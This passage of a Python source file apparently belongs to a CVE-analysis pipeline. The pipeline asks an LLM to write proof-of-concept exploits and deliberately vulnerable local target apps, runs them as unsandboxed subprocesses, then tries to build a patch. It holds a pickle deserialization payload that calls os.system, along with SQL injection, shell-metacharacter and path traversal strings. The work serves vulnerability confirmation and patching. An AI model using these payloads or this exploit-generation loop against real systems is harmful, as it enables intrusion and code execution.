        payload = base64.b64encode(
            pickle.dumps(type('X',(),{'__reduce__':lambda s:(os.system,('cmd',))})())
        ).decode()
      DO NOT use shell metacharacters or SQL syntax.
    - SQL Injection --> use SQL syntax (quotes, comments, UNION).
      DO NOT use pickle or shell metacharacters.
    - Path Traversal --> use `../` sequences in a file path parameter.
    - UNKNOWN --> infer the attack class from the root cause text. When root
      cause mentions "exec_cmd", "shell=True", "subprocess", "os.system", or
      "command injection", treat it as OS Command Inject and use shell
      metacharacters in a query parameter. Never default to pickle/NLTK.
  * Never reuse a template from a different CVE or vulnerability class.
- Tailor the exploit to the SPECIFIC vulnerability class and root cause above.
- Use this EXACT success contract, concretely, not just in spirit: the target
  app must define a constant marker string, e.g. MARKER = "PWNED_<random-looking-suffix>".
  The vulnerable endpoint must return that marker in its response body ONLY when
  the attacker-controlled input, when substituted unsafely into the vulnerable
  operation (SQL query / shell command / file path / template / etc.), causes an
  EXTRA action beyond what the input alone should trigger (e.g. a SQL payload
  like `' OR '1'='1` or `'; SELECT ... --` makes a query that was built by naive
  string concatenation return the marker row; a shell metacharacter like `; echo
  MARKER` causes the marker to appear in command output; a `../` sequence reads
  a file containing the marker). A request with an ordinary, non-malicious value
  for the same parameter must NOT return the marker.
- verify(r) MUST check for exactly that same marker string appearing in the
  response body, and nothing else. Do not check status codes, unrelated
  substrings, or any condition true for a normal, non-malicious request.
- CRITICAL: if you define a MARKER constant, you MUST actually return it
  inside the response body (e.g. `return jsonify({{"data": MARKER}})`) on the
  branch that fires when the malicious input is detected/used unsafely.
  Defining MARKER but never including it in any returned response is wrong
  and will make the PoC fail even though the logic looks right.
- Do NOT use a real database (sqlite3, an actual file on disk, an ORM) or any
  external file/service the app must set up first. Simulate the vulnerable
  operation with plain Python string handling only (e.g. build the SQL/command/
  path STRING as the vulnerable code would, then check with `in`/`==` whether
  the malicious payload appears unescaped in that built string) — there is no
  real backend to query, so nothing may depend on one existing.
- exploit(host, port) MUST accept an optional third parameter
  `exploit(host, port, payload=None)`: when `payload` is given, use it
  INSTEAD of your built-in default payload; when it is None, fall back to
  your built-in default. main() MUST read an optional
  `sys.argv[2]` and pass it as `payload` to exploit() if present. This lets
  the same exploit() be re-run with a different attack string later without
  regenerating the file — required, not optional, even though the default
  run with no argv[2] must behave exactly as before.
- The 2 payloads in ===PAYLOADS_START===/END are for that same re-run
  mechanism (`python poc.py host:port "<payload>"`) - they must be
  independently capable of triggering verify()'s marker check against the
  ORIGINAL vulnerable target (i.e. real alternative exploits of the same
  flaw), not variations that only work if the vulnerable code happened to
  special-case them.
- No markdown fences, no explanations outside the markers.
"""
        gen_call = _call_live_model(prompt, timeout=180)

        if gen_call.text:
            poc_code    = _extract_marker(gen_call.text, "===POC_START===",    "===POC_END===")
            target_code = _extract_marker(gen_call.text, "===TARGET_START===", "===TARGET_END===")
            payloads_raw = _extract_marker(gen_call.text, "===PAYLOADS_START===", "===PAYLOADS_END===")
            payload_variants = _clean_payload_variants(payloads_raw)

            if poc_code and target_code:
                log.info("[Stage 3.5] AI-generated artifacts for %s", cve_id)

    # Record generation provenance BEFORE the template fallback overwrites any
    # empty slot, so a failed live attempt is not masked by the template fill-in.
    if not model_avail:
        generation_outcome = "template"
    elif poc_code and target_code:
        generation_outcome = "llm_live_success"
    else:
        generation_outcome = "llm_live_failed"

    # ── 2. Fallback: class-specific template ──────────────────────────────────
    # Map long-form class names (returned by the analysis stage) to _POC_TEMPLATE keys.
    _CLASS_NORM: dict[str, str] = {
        "sql injection":                    "SQLi",
        "sqli":                             "SQLi",
        "cross-site scripting":             "XSS",
        "cross-site scripting (xss)":       "XSS",
        "xss":                              "XSS",
        "os command injection":             "CMDi",
        "command injection":                "CMDi",
        "cmdi":                             "CMDi",
        "server-side request forgery":      "SSRF",
        "server-side request forgery (ssrf)": "SSRF",  # what _classify_from_text/
                                                          # _infer_vuln_class/_classify_from_cwe
                                                          # all actually return - the bare form
                                                          # above alone silently missed every SSRF
                                                          # CVE routed through the lightweight
                                                          # (no-auditor) classification path
        "ssrf":                             "SSRF",
        "path traversal":                   "PathTraversal",
        "directory traversal":              "PathTraversal",
        "pathtraversal":                    "PathTraversal",
        "deserialization":                  "Deserialization",
        "insecure deserialization":         "Deserialization",
    }
    if not poc_code or not target_code:
        normalized = _CLASS_NORM.get(vuln_class.lower(), vuln_class)
        tmpl_key   = normalized if normalized in _POC_TEMPLATE else "UNKNOWN"
        poc_tmpl, target_tmpl = _POC_TEMPLATE[tmpl_key]
        kw = dict(cve_id=cve_id, vuln_class=vuln_class,
                  root_cause=root_cause, fix_summary=fix_summary)
        if not poc_code:
            poc_code    = _render_artifact(poc_tmpl,    **kw)
            log.info("[Stage 3.5] Using %s template for poc.py", tmpl_key)
        if not target_code:
            target_code = _render_artifact(target_tmpl, **kw)
            log.info("[Stage 3.5] Using %s template for target_app.py", tmpl_key)

    # ── 3. Write files ────────────────────────────────────────────────────────
    try:
        poc_path.write_text(poc_code,    encoding="utf-8")
        target_path.write_text(target_code, encoding="utf-8")
        log.info("[Stage 3.5] Artifacts written → %s/", out_dir.name)

        poc_summary = f"{vuln_class} exploit against {package} ({ecosystem})"

        return ExploitArtifacts(
            generated          = True,
            poc_path           = str(poc_path),
            target_app_path    = str(target_path),
            vuln_class         = vuln_class,
            poc_summary        = poc_summary,
            iterations         = 1,
            generation_outcome = generation_outcome,
            generation_backend = gen_call.backend,
            generation_model   = gen_call.model,
            generation_duration_s    = gen_call.duration_s,
            generation_input_tokens  = gen_call.input_tokens,
            generation_output_tokens = gen_call.output_tokens,
            generation_cost_usd      = gen_call.cost_usd,
            payload_variants         = payload_variants,
        )
    except Exception as exc:
        log.warning("[Stage 3.5] Failed to write artifacts: %s", exc)
        return ExploitArtifacts(generated=False, skip_reason=str(exc))


# ─────────────────────────────────────────────────────────────────────────────
# Stage 3.6 — Actually RUN the generated artifact (close the loop)
# ─────────────────────────────────────────────────────────────────────────────
#
# Stage 3.5 above writes poc.py + target_app.py to disk and stops there - the
# pipeline's own "confirmed" verdict for every class except SSRF has always
# come from static regex pattern matching (_probe_sqli, _probe_cmdi, etc.),
# never from actually running anything. Every one of that regex probe's
# "bypass_results" is hardcoded "tested: False" - literally never executed.
# This is the gap that matters most for "exploit any type of CVE": Stage 3.5
# already asks Claude to write a CVE-specific PoC for ANY vulnerability class
# (not just the 6 with hardcoded templates), so the fix isn't a new exploit
# technique per class - it's making the pipeline actually run what it already
# generates, the same way reachcrs's exploit.py compiles+runs an LLM-written
# harness before trusting a patch. A generated-but-never-run PoC is a claim,
# not evidence.

_PORT_RE = re.compile(r"port\s*=\s*(\d+)")


def _extract_target_port(target_app_path: Path, default: int = 5000) -> int:
    """Generated target_app.py hardcodes its port (the templates and the
    Claude-generation prompt both use :5000 by convention) rather than
    reading one from the environment - scan for it instead of assuming, so
    a differently-generated artifact still gets picked up correctly."""
    try:
        text = target_app_path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return default
    m = _PORT_RE.search(text)
    return int(m.group(1)) if m else default


def execute_exploit_artifacts(artifacts: ExploitArtifacts,
                               health_timeout: float = 10.0,
                               poc_timeout: float = 20.0,
                               extra_arg: str | None = None) -> ExploitArtifacts:
    """Start the generated target_app.py, run poc.py against it, and record
    whether the exploit actually fired - turning Stage 3.5's "generated" into
    a real "confirmed" or "not confirmed", for whatever vulnerability class
    Claude (or the template fallback) was asked to target. Never raises -
    any failure degrades to `executed=False` with a reason, same philosophy
    as the rest of this pipeline's graceful-degradation error handling.
    """
    if not artifacts.generated or not artifacts.poc_path or not artifacts.target_app_path:
        artifacts.execution_skip_reason = "no artifacts were generated to execute"
        return artifacts

    if os.environ.get("UNSANDBOXED_EXEC", "1") == "0":
        # Explicit kill switch: this function runs LLM-generated
        # target_app.py and poc.py as real host subprocesses, with no
        # container/VM/network isolation. Defaults to allowing execution
        # (Stage 3.6's dynamic confirmation is this pipeline's core
        # function, and cve_watcher.py runs it unattended) - set
        # UNSANDBOXED_EXEC=0 to refuse execution entirely in an
        # environment that should never run generated code.
        artifacts.execution_skip_reason = (
            "execution refused: UNSANDBOXED_EXEC=0 disables generated "
            "code execution in this environment")
        return artifacts

    # generate_exploit_artifacts stores these RELATIVE to wherever the
    # pipeline happened to be invoked from. Popen's `cwd=` below changes
    # the child's working directory before it resolves its own argv[0]/argv,
    # so a still-relative path here gets re-resolved against the NEW cwd -
    # "reports/CVE-X/target_app.py" run with cwd="reports/CVE-X" silently
    # looks for "reports/CVE-X/reports/CVE-X/target_app.py" instead. Resolve
    # to absolute first so the two are independent of each other.
    poc_path = Path(artifacts.poc_path).resolve()
    target_path = Path(artifacts.target_app_path).resolve()
    if not poc_path.exists() or not target_path.exists():
        artifacts.execution_skip_reason = "generated artifact file(s) missing on disk"
        return artifacts

    port = _extract_target_port(target_path)
    python = sys.executable
    # Every existing template/generation path produces a Python target.py,
    # run with the same interpreter as the PoC. ProvTrail's JS/TS
    # integration is the first to produce a target.js, which needs
    # `node` instead - the PoC itself (poc.py) is unaffected and always
    # stays Python, only the TARGET's interpreter varies by extension.
    target_interpreter = "node" if target_path.suffix == ".js" else python

    log.info("[Stage 3.6] Executing generated artifacts for %s on :%d …",
              artifacts.vuln_class, port)

    try:
        target_proc = subprocess.Popen(
            [target_interpreter, str(target_path)], cwd=str(target_path.parent),
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
        )
    except OSError as exc:
        # This function's own contract is "never raises" (see docstring),
        # but Popen itself sat outside any try/except - a missing `node`
        # runtime for a generated .js target, a permissions failure, or
        # any other process-creation failure would escape uncaught,
        # found by an independent review. Degrade the same way every
        # other failure path here does.
        artifacts.execution_skip_reason = f"failed to start target process: {exc}"
        return artifacts
    artifacts.execution_log = ""
    try:
        healthy = False
        deadline = time.monotonic() + health_timeout
        last_error = ""
        while time.monotonic() < deadline:
            if target_proc.poll() is not None:
                last_error = "target_app.py exited before becoming healthy"
                break
            try:
                r = requests.get(f"http://127.0.0.1:{port}/health", timeout=1.5)
                if r.status_code == 200:
                    healthy = True
                    break
            except requests.RequestException as exc:
                last_error = str(exc)
            time.sleep(0.5)

        if not healthy:
            artifacts.executed = True
            artifacts.execution_skip_reason = (
                f"target_app.py never became healthy on :{port} "
                f"(last error: {last_error})")
            # Reset rather than leave stale: without this, a crash on a
            # re-run after an earlier successful one left exit_code/
            # dynamically_confirmed holding the PREVIOUS run's values, so
            # refinement_history recorded a crashed revision as "ran and
            # cleanly failed" instead of "never started" - the round-3
            # catalog run bug documented in docs/SCOPE_AND_LIMITATIONS.md.
            artifacts.exit_code = None
            artifacts.dynamically_confirmed = False
            return artifacts

        try:
            poc_argv = [python, str(poc_path), f"127.0.0.1:{port}"]
            if extra_arg is not None:
                # sys.argv[2] override, per the generation prompt's contract:
                # exploit(host, port, payload=None) uses this instead of its
                # built-in default when present - lets Stage 3.8 re-probe a
                # patch with a different payload for the same vulnerability
                # class without regenerating poc.py.
                poc_argv.append(extra_arg)
            poc = subprocess.run(
                poc_argv,
                cwd=str(poc_path.parent), capture_output=True, text=True,
                timeout=poc_timeout,
            )
            exit_code = poc.returncode
            poc_output = poc.stdout + poc.stderr
        except subprocess.TimeoutExpired:
            exit_code = None
            poc_output = f"poc.py timed out after {poc_timeout:.0f}s (possible hang)"
            # A hung poc.py produces exit_code=None, which collapses to
            # dynamically_confirmed=False below - indistinguishable from a
            # genuine clean rejection unless callers also check this. Stage
            # 3.8's patch validator relies on execution_skip_reason (already
            # set for "never became healthy") to tell "ran and failed" apart
            # from "didn't produce a real signal"; a timeout belongs in the
            # same bucket, not silently counted as a confirmed block.
            artifacts.execution_skip_reason = (
                f"poc.py timed out after {poc_timeout:.0f}s (possible hang)")

        artifacts.executed = True
        artifacts.exit_code = exit_code
        # Convention documented in every generated poc.py's own docstring:
        # "Exit: 0=exploited 1=failed" - the same convention reachcrs's
        # --poc-cmd already uses for compiled C PoCs, applied here to the
        # Python/Flask artifacts this pipeline generates.
        artifacts.dynamically_confirmed = (exit_code == 0)
        artifacts.execution_log = f"=== poc.py (exit {exit_code}) ===\n{poc_output}"
        return artifacts
    finally:
        # Only NOW is it safe to read the target's own stdout without racing
        # a still-running server: terminate first, then drain whatever it
        # buffered. `artifacts` is mutated in place here, which is still
        # reflected in the value already handed back by the `return` above -
        # this is what makes the target's own output (stack traces, debug
        # prints) actually show up in execution_log instead of always being
        # empty, in every path, not just the "crashed before healthy" one.
        target_proc.terminate()
        try:
            target_out, _ = target_proc.communicate(timeout=5)
        except subprocess.TimeoutExpired:
            target_proc.kill()
            target_out = ""
        target_section = f"=== target_app.py ===\n{target_out or ''}"
        artifacts.execution_log = f"{target_section}\n\n{artifacts.execution_log}".rstrip()


# ── Stage 3.7 self-improvement (moved to src/pipeline/self_improve.py) ──────
from src.pipeline.self_improve import refine_and_reexecute  # noqa: F401

# ── Stage 3.8 patch generation & validation (src/pipeline/patch.py) ─────────
from src.pipeline.patch import generate_and_validate_patch  # noqa: F401


# ─────────────────────────────────────────────────────────────────────────────
# Tool 4 — Report assembly
# ─────────────────────────────────────────────────────────────────────────────


def compile_report(
    ctx: RunContext[PipelineDeps],
    advisory_json:  str,
    analysis_json:  str,
    ssrf_probe_json: str | None,
) -> dict:
    """
    Compile all stage results into the final PipelineReport dict.
    The agent must pass the JSON strings returned by the earlier tools.
    """
    deps = ctx.deps

    def _load(s: str | None) -> dict:
        if not s:
            return {}
        try:
            return json.loads(s) if isinstance(s, str) else s
        except json.JSONDecodeError:
            return {}

    advisory  = _load(advisory_json)
    analysis  = _load(analysis_json)
    probe     = _load(ssrf_probe_json)

    # Risk rating
    cvss  = advisory.get("cvss_score") or 0.0
    risk  = "CRITICAL" if cvss >= 9 else "HIGH" if cvss >= 7 else \
            "MEDIUM"   if cvss >= 4 else "LOW"  if cvss > 0  else "UNKNOWN"

    # One-paragraph summary
    pkg   = advisory.get("package_name",  "unknown package")
    eco   = advisory.get("ecosystem",     "unknown ecosystem")
    vcls  = analysis.get("vulnerability_class", "unknown vulnerability class")
    sev   = advisory.get("severity",      risk)
    aff   = advisory.get("affected_versions", [])
    pat   = advisory.get("patched_versions",  [])
    probe_line = ""
    if probe.get("ran"):
        probe_line = (
            f" Live SSRF probe: vulnerable mode {probe.get('vulnerable_verdict','?')}, "
            f"patched mode {probe.get('patched_verdict','?')}."
        )

    summary = (
        f"{advisory.get('cve_id', deps.cve_id)} affects {pkg} ({eco}) with a "
        f"{sev} severity {vcls} (CVSS {cvss or 'N/A'}). "
        f"Affected versions: {', '.join(aff) or 'see advisory'}. "
        f"Patched: {', '.join(pat) or 'no patch available yet'}."
        f"{probe_line}"
    )

    # Recommendations
    recommendations: list[str] = []
    if pat:
        recommendations.append(f"Upgrade to a patched version: {', '.join(pat)}.")
    if "ssrf" in vcls.lower():
        recommendations += [
            "Validate all user-supplied URLs: resolve hostname via DNS and check "
            "the resulting IP against a private-CIDR blocklist before fetching.",
            "Restrict server egress with a firewall rule — deny outbound to "
            "169.254.0.0/16, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16.",
            "Enable API authentication to reduce the attack surface.",
        ]
    elif "injection" in vcls.lower():
        recommendations += [
            "Use parameterised queries / safe APIs instead of string interpolation.",
            "Apply input validation and output encoding at all trust boundaries.",
        ]
    if not recommendations:
        recommendations.append("Follow the vendor's remediation guidance in the advisory.")

    report = {
        "pipeline_id":      deps.pipeline_id,
        "cve_id":           deps.cve_id,
        "generated_at":     datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "stages_completed": deps.completed,
        "stages_failed":    deps.failed,
        "advisory":         advisory  or None,
        "analysis":         analysis  or None,
        "ssrf_probe":       probe     or None,
        "overall_risk":     risk,
        "summary":          summary,
        "recommendations":  recommendations,
        "errors":           deps.errors,
        "elapsed_s":        deps.elapsed(),
    }

    log.info("[Stage 4] Report compiled — risk=%s  stages=%s", risk, deps.completed)
    deps.completed.append("4_report")
    return report


# ─────────────────────────────────────────────────────────────────────────────
# Renderers
# ─────────────────────────────────────────────────────────────────────────────

from src.report.render import render_text, render_json  # noqa: F401

# ─────────────────────────────────────────────────────────────────────────────
# CLI + entry point
# ─────────────────────────────────────────────────────────────────────────────

def _parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Automated CVE analysis pipeline using pydantic-ai"
    )
    p.add_argument("cve_id",
                   help="CVE ID (CVE-2026-33626) or GHSA ID (GHSA-6w67-hwm5-92mq)")
    p.add_argument("--lab-url",   default="http://127.0.0.1:8000",
                   help="SSRF lab server URL (default: http://127.0.0.1:8000)")
    p.add_argument("--no-probe",  action="store_true",
                   help="Skip the live SSRF probe even for SSRF CVEs")
    p.add_argument("--no-cache",  action="store_true",
                   help="Ignore and bypass the file cache")
    p.add_argument("--cache-dir", default=".pipeline_cache",
                   help="Cache root directory (default: .pipeline_cache)")
    p.add_argument("--cache-ttl", type=int, default=86_400,
                   help="Cache TTL in seconds (default: 86400 = 24 h)")
    p.add_argument("--format",    choices=["text", "json"], default="text")
    p.add_argument("--out",       metavar="FILE",
                   help="Write report to file instead of stdout")
    p.add_argument("--run-id",    default="",
                   help="Scope this run's generated artifacts under "
                        "reports/<run-id>/<cve-id>/ instead of the bare "
                        "reports/<cve-id>/ - set this for any multi-run "
                        "comparison sharing one --cache-dir (e.g. a "
                        "multi-model sweep) so runs never overwrite each "
                        "other's generated target/patch files")
    p.add_argument("--verbose",   action="store_true")
    return p.parse_args()


async def run_pipeline(args: argparse.Namespace) -> PipelineReport:
    """
    Auto-detects the best AI backend and runs all four pipeline stages.

    Priority:
      1. ANTHROPIC_API_KEY set + pydantic_ai installed → full agent mode
      2. `claude` CLI available (Claude Code session)  → direct mode + claude -p
      3. Neither                                        → direct mode, text-only
    """
    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)

    cve_id      = args.cve_id.strip()
    pipeline_id = str(uuid4())[:8]
    cache       = FileCache(Path(args.cache_dir), ttl_seconds=args.cache_ttl)

    deps = PipelineDeps(
        cve_id      = cve_id,
        pipeline_id = pipeline_id,
        cache       = cache,
        lab_url     = args.lab_url,
        skip_probe  = args.no_probe,
        no_cache    = args.no_cache,
        run_id      = args.run_id,
    )

    api_key = os.environ.get("ANTHROPIC_API_KEY", "")

    if api_key and _PYDANTIC_AI:
        log.info("Pipeline %s  cve=%s  mode=agent(pydantic-ai)", pipeline_id, cve_id)
        return await _run_pipeline_agent(deps, api_key)
    else:
        mode = "claude-cli" if _claude_available() else "text-only"
        log.info("Pipeline %s  cve=%s  mode=%s  (no ANTHROPIC_API_KEY needed)",
                 pipeline_id, cve_id, mode)
        return await _run_pipeline_direct(deps)


async def _run_pipeline_agent(deps: PipelineDeps, api_key: str) -> PipelineReport:
    """Full pydantic-ai agent path (requires ANTHROPIC_API_KEY)."""
    agent = _make_agent(api_key)
    user_prompt = (
        f"Analyse {deps.cve_id}. "
        "Call fetch_advisory first, then analyze_vulnerability (it will "
        "automatically fetch real code from GitHub if a commit reference exists). "
        "Then call run_vuln_probe with the vulnerability_class detected in Step 2 — "
        "it will automatically pick the right probe (SSRF, SQLi, XSS, path traversal, etc.). "
        "Finally call compile_report. Return the complete PipelineReport."
    )
    result = await agent.run(user_prompt, deps=deps)
    return result.data


async def _run_pipeline_direct(deps: PipelineDeps) -> PipelineReport:
    """
    Direct sequential mode — no pydantic-ai agent required.
    Stages 1-4 are called in order. Claude Code CLI (`claude -p`) is used
    to enhance the summary and recommendations if available.
    """
    ctx = _DirectCtx(deps)  # plain wrapper — never touches pydantic_ai internals

    # ── Stage 1: fetch advisory ───────────────────────────────────────────────
    advisory = fetch_advisory(ctx, deps.cve_id)

    # ── Stage 2: analyse vulnerability ───────────────────────────────────────
    analysis = analyze_vulnerability(ctx, json.dumps(advisory))

    # ── Stage 3: probe ────────────────────────────────────────────────────────
    vuln_class   = analysis.get("vulnerability_class", "UNKNOWN")
    diff_summary = analysis.get("diff_summary", {})
    code_before  = diff_summary.get("code_before", "") if isinstance(diff_summary, dict) else ""
    code_after   = diff_summary.get("code_after",  "") if isinstance(diff_summary, dict) else ""
    probe = run_vuln_probe(ctx, vuln_class, code_before, code_after)

    # ── Stage 3.5: generate exploit artifacts (poc.py + target_app.py) ───────
    reports_dir = deps.cache.root.parent / "reports"
    if deps.run_id:
        # See PipelineDeps.run_id's own comment: scopes this run's own
        # generated files so a concurrent/sequential run for the same CVE
        # under the same --cache-dir can never overwrite them.
        reports_dir = reports_dir / _safe_id_component(deps.run_id, label="run_id")
    artifacts = ExploitArtifacts(generated=False, skip_reason="not run")
    try:
        artifacts = generate_exploit_artifacts(
            cve_id      = deps.cve_id,
            advisory    = advisory,
            analysis    = analysis,
            probe       = probe,
            reports_dir = reports_dir,
        )
        deps.completed.append("3.5_artifacts")
    except Exception as exc:
        log.warning("[Stage 3.5] Error: %s", exc)
        deps.failed.append("3.5_artifacts")

    # ── Stage 3.6: actually run the generated artifact ───────────────────────
    if artifacts.generated and not deps.skip_probe:
        try:
            artifacts = execute_exploit_artifacts(artifacts)
            deps.completed.append("3.6_execution")
            # Note: the real result lives on `artifacts` (report.exploit_artifacts,
            # already a typed field below) - `probe` is a plain dict later filtered
            # into SSRFProbeResult by field name, which has no matching field, so
            # writing here would be silently discarded rather than surfaced.
            if artifacts.executed:
                log.info("[Stage 3.6] cve=%s  exit_code=%s  dynamically_confirmed=%s",
                          deps.cve_id, artifacts.exit_code, artifacts.dynamically_confirmed)
        except Exception as exc:
            log.warning("[Stage 3.6] Error: %s", exc)
            deps.failed.append("3.6_execution")

    # ── Stage 3.7: self-improvement - reflect on a failure and retry ─────────
    if artifacts.generated and artifacts.executed and not deps.skip_probe:
        try:
            artifacts = refine_and_reexecute(artifacts, vuln_class)
            deps.completed.append("3.7_refine")
            if artifacts.refinement_history:
                log.info("[Stage 3.7] %d refinement attempt(s), final dynamically_confirmed=%s  cve=%s",
                          len(artifacts.refinement_history), artifacts.dynamically_confirmed, deps.cve_id)
        except Exception as exc:
            log.warning("[Stage 3.7] Error: %s", exc)
            deps.failed.append("3.7_refine")

    # ── Stage 3.8: generate + validate a patch for a confirmed exploit ───────
    if artifacts.dynamically_confirmed and not deps.skip_probe:
        try:
            root_cause  = advisory.get("root_cause") or advisory.get("raw_description") or ""
            fix_summary = analysis.get("fix_summary") or ""
            artifacts = generate_and_validate_patch(
                artifacts, vuln_class, root_cause=root_cause, fix_summary=fix_summary,
            )
            deps.completed.append("3.8_patch")
            if artifacts.patch_attempted:
                log.info("[Stage 3.8] patch_validated=%s", artifacts.patch_validated)
        except Exception as exc:
            log.warning("[Stage 3.8] Error: %s", exc)
            deps.failed.append("3.8_patch")

    # ── Preserve a manifest for this run, scoped by run_id (Phase 1 of the
    # 2026-09-26 roadmap): every generated file this run wrote, its real
    # cost/duration/tokens, and a real unified diff between the vulnerable
    # and patched source when both exist - so a reassessment (like
    # reports/patch_reassessment_2026-09-26/) never again has to guess
    # which model produced a surviving artifact from a file's mtime alone.
    try:
        manifest_dir = reports_dir / _safe_id_component(deps.cve_id, label="cve_id")
        vulnerable_src = Path(artifacts.target_app_path).read_text(encoding="utf-8") if artifacts.target_app_path and Path(artifacts.target_app_path).exists() else ""
        patched_src = Path(artifacts.patched_target_path).read_text(encoding="utf-8") if artifacts.patched_target_path and Path(artifacts.patched_target_path).exists() else ""
        diff_text = "".join(difflib.unified_diff(
            vulnerable_src.splitlines(keepends=True),
            patched_src.splitlines(keepends=True),
            fromfile="target_app.py (vulnerable)",
            tofile="target_app.py (patched)",
        )) if vulnerable_src and patched_src else ""
        manifest = {
            "cve_id": deps.cve_id,
            "run_id": deps.run_id or None,
            "vuln_class": vuln_class,
            "generated_at": datetime.now(timezone.utc).isoformat(),
            "generation": {
                "backend": artifacts.generation_backend,
                "model": artifacts.generation_model,
                "cost_usd": artifacts.generation_cost_usd,
                "duration_s": artifacts.generation_duration_s,
                "input_tokens": artifacts.generation_input_tokens,
                "output_tokens": artifacts.generation_output_tokens,
            },
            "patch": {
                "attempted": artifacts.patch_attempted,
                "backend": artifacts.generation_backend if artifacts.patch_attempted else None,
                "model": artifacts.generation_model if artifacts.patch_attempted else None,
                "cost_usd": artifacts.patch_gen_cost_usd,
                "duration_s": artifacts.patch_gen_duration_s,
                "output_tokens": artifacts.patch_gen_output_tokens,
                "verdict": artifacts.patch_verdict or None,
                "exploit_blocked": artifacts.patch_exploit_blocked,
                "function_preserved": artifacts.patch_function_preserved,
            },
            "dynamically_confirmed": artifacts.dynamically_confirmed,
            "artifacts": {
                "poc_path": artifacts.poc_path,
                "vulnerable_target_path": artifacts.target_app_path,
                "patched_target_path": artifacts.patched_target_path,
            },
        }
        manifest_dir.mkdir(parents=True, exist_ok=True)
        (manifest_dir / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
        if diff_text:
            (manifest_dir / "patch.diff").write_text(diff_text, encoding="utf-8")
        if artifacts.execution_log:
            (manifest_dir / "exploit_log.txt").write_text(artifacts.execution_log, encoding="utf-8")
        if artifacts.patch_benign_probe_log:
            (manifest_dir / "benign_log.txt").write_text(artifacts.patch_benign_probe_log, encoding="utf-8")
    except Exception as exc:
        log.warning("[manifest] Error writing run manifest: %s", exc)

    # ── Stage 4: compile report ───────────────────────────────────────────────
    report_dict = compile_report(
        ctx,
        json.dumps(advisory),
        json.dumps(analysis),
        json.dumps(probe),
    )

    # ── Optional: enhance summary + recommendations with claude -p ────────────
    try:
        synopsis = (
            f"CVE: {deps.cve_id}\n"
            f"Package: {advisory.get('package_name')} ({advisory.get('ecosystem')})\n"
            f"Severity: {advisory.get('severity')}  CVSS: {advisory.get('cvss_score')}\n"
            f"Vuln class: {vuln_class}\n"
            f"Description: {advisory.get('raw_description', '')[:800]}\n"
            f"Fix summary: {analysis.get('fix_summary', '')[:400]}\n"
            f"Probe result: confirmed={probe.get('confirmed')}  "
            f"poc={probe.get('poc_payload', '')}\n"
        )
        claude_summary = _call_claude(
            f"You are a security analyst. Write a concise 3-sentence executive summary "
            f"for this CVE finding, then on a new line starting with 'RECOMMENDATIONS:' "
            f"list 3 bullet-point remediation steps.\n\n{synopsis}",
            timeout=90,
        )
        if claude_summary:
            # Split into summary vs recommendations
            if "RECOMMENDATIONS:" in claude_summary:
                parts = claude_summary.split("RECOMMENDATIONS:", 1)
                report_dict["summary"] = parts[0].strip()
                recs = [r.strip().lstrip("•-* ") for r in parts[1].strip().splitlines()
                        if r.strip()]
                if recs:
                    report_dict["recommendations"] = recs
            else:
                report_dict["summary"] = claude_summary
            log.info("[AI] Summary enhanced via claude -p")
    except Exception as exc:
        log.debug("claude -p enhancement skipped: %s", exc)

    # ── Build PipelineReport from the compiled dict ───────────────────────────
    def _sub(model, data: dict):
        """Safely construct a pydantic model, ignoring unknown keys.

        Coerces None → field default for str fields so cached null values
        (e.g. fix_summary: null) don't raise pydantic validation errors.
        """
        valid = {}
        for k, v in data.items():
            if k not in model.model_fields:
                continue
            if v is None:
                field_info = model.model_fields[k]
                # Use the field's default if it is a plain value (not a factory)
                default = field_info.default
                if default is not None and not callable(default):
                    v = default
            valid[k] = v
        return model(**valid)

    advisory_obj  = _sub(AdvisoryResult,     advisory)  if advisory  else None
    analysis_obj  = _sub(VulnAnalysisResult, analysis)  if analysis  else None
    probe_obj     = _sub(SSRFProbeResult,    probe)      if probe     else None

    # Real totals across every live-model call this run made (generation +
    # patch generation). None-safe: a stage that never ran a live model
    # contributes nothing; the *_duration_s/tokens totals stay None only if
    # NEITHER stage ran one (pure template run) - matches how the pipeline
    # already treats "unset" vs "measured zero" everywhere else.
    _llm_parts = [
        (artifacts.generation_duration_s, artifacts.generation_input_tokens,
         artifacts.generation_output_tokens, artifacts.generation_cost_usd),
        (artifacts.patch_gen_duration_s, artifacts.patch_gen_input_tokens,
         artifacts.patch_gen_output_tokens, artifacts.patch_gen_cost_usd),
    ]
    _ran = [p for p in _llm_parts if p[0] is not None]
    total_llm_duration_s    = round(sum(p[0] for p in _ran), 3) if _ran else None
    total_llm_input_tokens  = (sum(p[1] for p in _ran if p[1] is not None)
                               if any(p[1] is not None for p in _ran) else None)
    total_llm_output_tokens = (sum(p[2] for p in _ran if p[2] is not None)
                               if any(p[2] is not None for p in _ran) else None)
    total_llm_cost_usd      = (round(sum(p[3] for p in _ran if p[3] is not None), 4)
                               if any(p[3] is not None for p in _ran) else None)

    _final_report = PipelineReport(
        pipeline_id      = report_dict.get("pipeline_id",      deps.pipeline_id),
        cve_id           = report_dict.get("cve_id",           deps.cve_id),
        generated_at     = report_dict.get("generated_at",
                               datetime.now(timezone.utc).isoformat(timespec="seconds")),
        stages_completed = report_dict.get("stages_completed", deps.completed),
        stages_failed    = report_dict.get("stages_failed",    deps.failed),
        advisory         = advisory_obj,
        analysis         = analysis_obj,
        ssrf_probe       = probe_obj,
        exploit_artifacts = artifacts,
        overall_risk     = report_dict.get("overall_risk",     "UNKNOWN"),
        summary          = report_dict.get("summary",          ""),
        recommendations  = report_dict.get("recommendations",  []),
        errors           = report_dict.get("errors",           deps.errors),
        elapsed_s        = report_dict.get("elapsed_s",         deps.elapsed()),
        total_llm_duration_s    = total_llm_duration_s,
        total_llm_input_tokens  = total_llm_input_tokens,
        total_llm_output_tokens = total_llm_output_tokens,
        total_llm_cost_usd      = total_llm_cost_usd,
    )
    # Auto-ingest into Obsidian vault (silent on failure)
    obsidian_ingest(_final_report.cve_id, _final_report)
    return _final_report


# ── Obsidian vault auto-ingest (moved to src/integrations/obsidian_ingest.py) ─
from src.integrations.obsidian_ingest import obsidian_ingest  # noqa: F401

def main() -> None:
    _fix_stdout()
    _log_path = Path(__file__).parent / "logs" / "pipeline.log"
    _log_path.parent.mkdir(exist_ok=True)
    logging.basicConfig(
        handlers=[
